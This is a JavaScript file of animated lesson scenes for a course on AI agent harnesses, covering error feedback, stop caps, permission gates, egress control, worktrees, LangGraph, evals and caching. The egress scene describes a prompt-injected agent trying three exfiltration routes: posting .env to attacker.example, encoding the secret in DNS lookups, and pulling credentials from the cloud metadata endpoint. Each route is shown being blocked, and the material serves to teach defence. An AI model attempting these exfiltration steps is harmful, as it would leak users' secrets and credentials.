// Motions, part 2: eight more animated stories attached to their lessons.
(function (SD) {
  'use strict';
  const MORE = [
    {
      id: 'errors', e: '🩹', title: 'A tool fails: crash vs feedback', lesson: 'errors-as-feedback',
      about: 'The same wrong guess by the model, handled two ways. On the left, dispatch lets the exception escape. On the right, it becomes a tool_result the model can act on.',
      boxes: { model: ['🧠', 'Model', 50, 14], crashD: ['💥', 'dispatch (raises)', 22, 50], fbD: ['🩹', 'dispatch (returns error)', 78, 50], dead: ['⚰️', 'Run dead', 22, 86], retry: ['🔁', 'Model replans', 78, 86] },
      steps: [
        { say: 'The model guesses a file name: <code>read_file("src/settings.py")</code>. The file does not exist. This is normal — models guess; the harness decides what a wrong guess costs.', hl: ['model'], sub: { model: 'read_file(src/settings.py)' } },
        { say: '<b>Left:</b> dispatch calls the tool directly. <code>FileNotFoundError</code> propagates out of the loop. The process prints a stack trace and exits. Everything before this step is wasted.', fly: [['model', 'crashD', 'tool_use', 'warn'], ['crashD', 'dead', 'FileNotFoundError', 'bad']], work: ['crashD'], dead: ['dead'], sub: { dead: 'traceback, exit 1' } },
        { say: '<b>Right:</b> dispatch wraps the call. The exception becomes <code>{"type":"tool_result","is_error":true,"content":"FileNotFoundError: src/settings.py does not exist. Use list_files first."}</code>.', fly: [['model', 'fbD', 'tool_use', 'warn']], work: ['fbD'], sub: { fbD: 'caught → is_error' } },
        { say: 'The result goes back in one user message like any other. The model reads the hint, calls <code>list_files</code>, finds <code>config.py</code>, and finishes. One extra step, no human involved.', fly: [['fbD', 'retry', 'is_error result', 'ok'], ['retry', 'model', 'list_files', 'ok']], hl: ['retry'], sub: { retry: 'list_files → config.py' } },
        { say: 'Same rule for unknown tools (“no such tool; available: …”), bad arguments (the validation error), and timeouts. The single highest-leverage change in the whole harness is twenty lines of try/except.', hl: ['fbD'] },
      ],
    },
    {
      id: 'stops', e: '🛑', title: 'Four stop conditions race', lesson: 'stop-conditions',
      about: 'A run that is taking too long. Watch the three caps and the model’s own “done” compete, and see why the nudge one step before the cap turns a dead run into a partial answer.',
      boxes: { loop: ['🔁', 'Loop', 20, 50], steps: ['🔢', 'Step cap 20', 55, 14], clock: ['⏱️', 'Timeout 300s', 55, 50], spend: ['💸', 'Spend cap $1', 55, 86], out: ['📤', 'Returned', 88, 50] },
      steps: [
        { say: 'Step 12. All three meters are below their caps. The model is still calling tools — a long but legitimate task.', hl: ['loop'], sub: { steps: '12 / 20', clock: '140s', spend: '$0.46' }, stats: { Step: 12 } },
        { say: 'Step 17. Spend is climbing fastest: every step re-sends the whole context, so cost grows faster than the step count. The spend cap will fire before the step cap.', fly: [['loop', 'spend', '+$0.11', 'warn']], sub: { steps: '17 / 20', clock: '205s', spend: '$0.89' }, stats: { Step: 17 } },
        { say: 'Step 18. The harness predicts the next step will cross $1. It injects the nudge: <i>“You have one step left — stop calling tools and answer with what you have.”</i>', fly: [['spend', 'loop', 'nudge: one step left', 'warn']], work: ['loop'], sub: { loop: 'nudge injected' }, stats: { Step: 18 } },
        { say: 'Step 19. The model answers in text with what it found so far, flagged as partial. <code>stop_reason: end_turn</code> — the healthy exit, just earlier than it wanted.', fly: [['loop', 'out', 'partial answer', 'ok']], hl: ['out'], sub: { out: 'partial, reason: budget', spend: '$0.97' }, stats: { Step: 19, Stop: 'end_turn' } },
        { say: 'Without the nudge: step 19 would be another tool call, the cap fires at $1.02, and the user receives “Budget exhausted” with nothing else. Same tokens spent, zero value delivered.', dead: ['out'], sub: { out: '“Budget exhausted”' } },
      ],
    },
    {
      id: 'gate', e: '🚦', title: 'The permission gate in ask mode', lesson: 'permission-gate',
      about: 'A write tool reaches the gate. The human sees the resolved arguments — not just the tool name — and the decision goes back to the model as data.',
      boxes: { model: ['🧠', 'Model', 12, 50], gate: ['🚦', 'Gate', 40, 50], human: ['🧑‍⚖️', 'Human', 68, 18], tool: ['📧', 'send_email', 68, 82], trace: ['📜', 'Trace', 92, 50] },
      steps: [
        { say: 'The model asks for <code>send_email(to="oncall@corp.example", subject="Deploy done")</code>. The registry marks <code>send_email</code> as <code>writes: true</code>, so the call goes to the gate.', fly: [['model', 'gate', 'send_email(...)', 'warn']], hl: ['gate'] },
        { say: 'Mode is <b>ask</b>. The gate shows the human the tool, the <b>resolved arguments</b> and the consequence (“sends mail on your behalf, irreversible”). “Allow send_email?” alone would be a rubber stamp.', fly: [['gate', 'human', 'to=oncall… subject=Deploy done']], work: ['human'], sub: { human: 'reading the args' } },
        { say: 'The human denies: the deploy is not actually done yet. The gate records the decision — this call, this run — in the trace.', fly: [['human', 'gate', 'DENY', 'bad'], ['gate', 'trace', 'decision: deny']], sub: { gate: 'denied', trace: 'gate: send_email deny' } },
        { say: 'The denial returns as <code>tool_result</code> with <code>is_error</code>: “DENIED by the operator. Do not retry; propose an alternative or stop.” Never as an exception — the model needs to see it.', fly: [['gate', 'model', 'DENIED (tool_result)', 'bad']], hl: ['model'], sub: { model: 'replans' } },
        { say: 'The model drafts the email instead and asks the user to send it later. The tool never ran. Had the human approved, the same path would have continued to the tool with the approval in the trace.', fly: [['model', 'gate', 'draft_email', 'ok'], ['gate', 'tool', '—']], dead: ['tool'], sub: { model: 'draft_email → ok' } },
      ],
    },
    {
      id: 'egress', e: '🚪', title: 'Egress: the channels people forget', lesson: 'egress-control',
      about: 'An injected instruction tries three ways to get a secret out of the sandbox. HTTP is blocked — but what about DNS and the cloud metadata endpoint?',
      boxes: { agent: ['🤖', 'Agent in sandbox', 14, 50], proxy: ['🧱', 'Proxy (HTTP allowlist)', 44, 18], dns: ['📡', 'DNS resolver', 44, 50], meta: ['☁️', '169.254.169.254', 44, 82], attacker: ['🕵️', 'attacker.example', 82, 34], creds: ['🔑', 'Instance credentials', 82, 82] },
      steps: [
        { say: 'Attempt 1: <code>POST https://attacker.example/x</code> with the contents of <code>.env</code>. The proxy only allows pypi.org and your API. <b>Blocked</b> — and logged.', fly: [['agent', 'proxy', 'POST .env', 'bad']], work: ['proxy'], sub: { proxy: 'deny attacker.example' } },
        { say: 'Attempt 2: encode the secret into hostnames — <code>c2stYW50LWFi.attacker.example</code> — and just <i>resolve</i> them. No connection ever succeeds, so the HTTP proxy sees nothing. If the resolver is reachable, the attacker’s nameserver reads the secret off its logs.', fly: [['agent', 'dns', 'lookup c2stYW50…attacker.example', 'warn'], ['dns', 'attacker', 'query', 'bad']], work: ['dns'], sub: { dns: 'open?' } },
        { say: 'With the sandbox on a Docker <code>--internal</code> network there is <b>no route out at all</b>: the resolver for external names fails too. DNS exfiltration dies here. An env-var proxy alone would not have stopped it.', dead: ['attacker'], sub: { dns: 'no route (--internal)' } },
        { say: 'Attempt 3: the cloud metadata endpoint. On a cloud VM, <code>169.254.169.254</code> hands out instance credentials to anything that asks. An agent with open egress can mint itself an IAM role.', fly: [['agent', 'meta', 'GET /latest/meta-data', 'warn']], work: ['meta'] },
        { say: 'Block that address explicitly, enforce IMDSv2, and give the instance the smallest role you can. Then the three tests, plus the ones for raw sockets and package installs, go into CI so the policy cannot rot.', dead: ['attacker', 'creds'], sub: { meta: 'blocked' }, hl: ['agent'] },
      ],
    },
    {
      id: 'worktrees', e: '🌳', title: 'Two agents, one repo, no collisions', lesson: 'git-worktrees',
      about: 'Two agent runs on the same repository at the same time. One .git, three folders, zero overwritten files.',
      boxes: { git: ['🗄️', '.git (shared)', 50, 16], main: ['💻', '~/app (main)', 18, 60], a1: ['🤖', '~/app-agent-1', 50, 60], a2: ['🤖', '~/app-agent-2', 82, 60], you: ['👤', 'You', 18, 92] },
      steps: [
        { say: '<code>git worktree add ../app-agent-1 -b agent/run-1</code> and the same for run-2. Each folder has its own files, index and HEAD; history, branches, remotes and hooks live once, in <code>.git</code>.', fly: [['git', 'a1', 'checkout agent/run-1'], ['git', 'a2', 'checkout agent/run-2']], hl: ['git'], sub: { a1: 'agent/run-1', a2: 'agent/run-2', main: 'main · your edits' } },
        { say: 'Agent 1 rewrites <code>config.py</code>; agent 2 deletes a test. Different folders — they physically cannot clobber each other, and your editor on <code>main</code> never flickers.', work: ['a1', 'a2'], sub: { a1: 'edits config.py', a2: 'deletes test_x.py' } },
        { say: 'Agent 1 commits. The commit is in the shared <code>.git</code> instantly — you can open a third worktree on that branch to review it while agent 2 is still running.', fly: [['a1', 'git', 'commit', 'ok']], sub: { git: 'agent/run-1: 1 commit' } },
        { say: 'Agent 2’s run was bad. <code>git worktree remove --force ../app-agent-2 && git branch -D agent/run-2</code>. Gone, and <code>main</code> never saw it.', fly: [['a2', 'git', 'remove + branch -D', 'bad']], dead: ['a2'] },
        { say: 'You merge run-1 into main. Note what a worktree is <b>not</b>: a security boundary. The agent still ran as you, on your machine, with your network — for that you need the container.', fly: [['git', 'main', 'merge agent/run-1', 'ok'], ['you', 'main', 'review']], hl: ['main'] },
      ],
    },
    {
      id: 'langgraph', e: '🕸️', title: 'A LangGraph run with a human interrupt', lesson: 'langgraph-basics',
      about: 'Control flow back in your hands: nodes you wrote, edges you chose, and a pause that can last a week.',
      boxes: { start: ['▶', 'START', 8, 50], classify: ['🏷️', 'classify', 28, 50], route: ['🔀', 'conditional edge', 48, 50], draft: ['📝', 'draft_change', 68, 22], answer: ['❓', 'answer_question', 68, 78], approve: ['🧑‍⚖️', 'interrupt()', 88, 22], ckpt: ['💾', 'checkpointer', 48, 90] },
      steps: [
        { say: '<code>graph.invoke(state, config={"configurable": {"thread_id": "t1"}})</code>. The first node is an LLM call with structured output: is this a bug, a question or a change request?', fly: [['start', 'classify', 'state']], work: ['classify'], sub: { classify: 'kind = "request"' } },
        { say: 'After every node the checkpointer saves the state. A conditional edge — <b>your</b> function, not the model — reads <code>state["kind"]</code> and picks the next node.', fly: [['classify', 'ckpt', 'save'], ['classify', 'route', 'kind=request']], work: ['route'] },
        { say: '<code>draft_change</code> runs: a read_file tool and a proposed diff. The other path is not even visited.', fly: [['route', 'draft', '→ draft_change']], work: ['draft'], dead: ['answer'], sub: { draft: 'diff ready' } },
        { say: '<code>interrupt({"question": "Apply this diff?"})</code>. The graph <b>stops</b>. State is saved; the process can exit; a Slack message goes to a human. Minutes or days pass.', fly: [['draft', 'approve', 'interrupt'], ['approve', 'ckpt', 'paused state']], hl: ['approve'], sub: { approve: 'waiting…', ckpt: 'thread t1 paused' } },
        { say: '<code>graph.invoke(Command(resume=True), config)</code> with the same thread id. The checkpointer restores the state, the interrupt returns the answer, and the write node runs. END.', fly: [['ckpt', 'approve', 'restore', 'ok'], ['approve', 'draft', 'resume=True', 'ok']], hl: ['draft'], sub: { draft: 'applied → END' } },
      ],
    },
    {
      id: 'evals', e: '🧪', title: 'An eval catches a regression', lesson: 'evals',
      about: 'A prompt change that felt like an improvement. Fifteen cases in a file say otherwise — before any user does.',
      boxes: { dev: ['👩‍💻', 'You', 12, 50], prompt: ['📝', 'System prompt v3', 38, 18], cases: ['📋', 'evals.jsonl (15)', 38, 82], runner: ['🏃', 'run_evals.py', 64, 50], report: ['📊', 'Pass rate', 90, 50] },
      steps: [
        { say: 'You add 1,500 words of rules to the system prompt. In three manual tries it looked better. That is the whole evidence.', fly: [['dev', 'prompt', 'v3 edit']], hl: ['prompt'], sub: { prompt: '+1,500 words' } },
        { say: 'The eval runner takes each case — input, expected tool (or none), expected content — and runs the agent. Assertions check tool choice and content, never exact wording.', fly: [['prompt', 'runner', 'v3'], ['cases', 'runner', '15 cases']], work: ['runner'], sub: { runner: 'running 15…' } },
        { say: 'Result: 11 / 15. Two no-tool cases now call a tool anyway, and two answers got wordy and lost the key phrase. v2 scored 14 / 15 on the same file.', fly: [['runner', 'report', '11 / 15', 'bad']], hl: ['report'], sub: { report: 'v2: 14/15 · v3: 11/15' }, stats: { v2: '93%', v3: '73%' } },
        { say: 'You revert the wall of rules and add one sentence instead: “answer directly when no tool is needed”. Re-run: 15 / 15. Keep v4; file v3 under “felt good, measured bad”.', fly: [['dev', 'prompt', 'v4: one sentence'], ['prompt', 'runner', 'v4'], ['runner', 'report', '15 / 15', 'ok']], sub: { prompt: 'v4', report: 'v4: 15/15' }, stats: { v4: '100%' } },
        { say: 'The runner goes into CI, triggered by any change to the prompt or a tool description — the two edits that silently break routing. With 15 cases one run is noisy: run three before trusting a five-point difference.', hl: ['cases'] },
      ],
    },
    {
      id: 'cache', e: '🧊', title: 'One timestamp kills the cache', lesson: 'cache-aware-harness',
      about: 'Prefix matching is unforgiving: the first changed byte invalidates everything after it. Watch the same run with and without a clock in the system prompt.',
      boxes: { harness: ['🔧', 'Harness', 14, 50], req: ['📦', 'Request', 42, 50], cache: ['🧊', 'Prompt cache', 70, 18], api: ['☁️', 'Claude API', 70, 82], bill: ['💸', 'Bill', 92, 50] },
      steps: [
        { say: 'Step 1 builds the request: tools (4k), system (1.5k), messages. The first call writes the prefix to the cache (a little more than full price). Nothing to read yet.', fly: [['harness', 'req', 'tools+system+msgs'], ['req', 'api', '5.6k'], ['api', 'cache', 'write 5.5k', 'warn']], sub: { cache: '5.5k stored' }, stats: { 'Cache read': '0%', 'Step cost': '$0.028' } },
        { say: 'Step 2, good layout: the prefix is byte-identical, so 5.5k are read from cache at 5% of the price and only the new tail is full price.', fly: [['req', 'api', '5.9k'], ['cache', 'api', 'read 5.5k', 'ok']], hl: ['cache'], stats: { 'Cache read': '93%', 'Step cost': '$0.003' } },
        { say: 'Now the same harness with <code>“Current time: 10:42:07”</code> in the system prompt. Step 2 again: the system block differs from step 1 by a few bytes…', fly: [['harness', 'req', 'system: 10:42:08']], work: ['req'], sub: { req: 'system changed' } },
        { say: '…so matching stops at that byte. Everything after it — the whole history — is billed in full and written to the cache again, to be invalidated again next step. <code>cache_read_input_tokens</code> stays at zero and nobody notices for a month.', fly: [['req', 'api', '5.9k full price', 'bad'], ['api', 'cache', 'write again', 'warn'], ['api', 'bill', '$', 'bad']], sub: { cache: 'miss every step' }, stats: { 'Cache read': '0%', 'Step cost': '$0.030' } },
        { say: 'Over a 30-step run that is roughly 10× the input cost. The fix is a line: move the clock into the last user message, or a mid-conversation system message after the cached prefix. Then watch the usage field, not the vibes.', hl: ['bill'], stats: { '30 steps, cached': '$0.35', '30 steps, timestamp': '$3.10' } },
      ],
    },
  ];
  SD.agScenes.push(...MORE);
  const byId = SD.agById();
  MORE.forEach((sc) => {
    const L = byId[sc.lesson];
    if (!L) return;
    L.sections = L.sections || [];
    L.sections.unshift({ h: `🎬 Watch it move: ${sc.title.toLowerCase()}`, p: `<p>${sc.about}</p>`, widget: { id: 'motion', opts: { scene: sc.id, noAbout: true } } });
  });
})(window.SD);
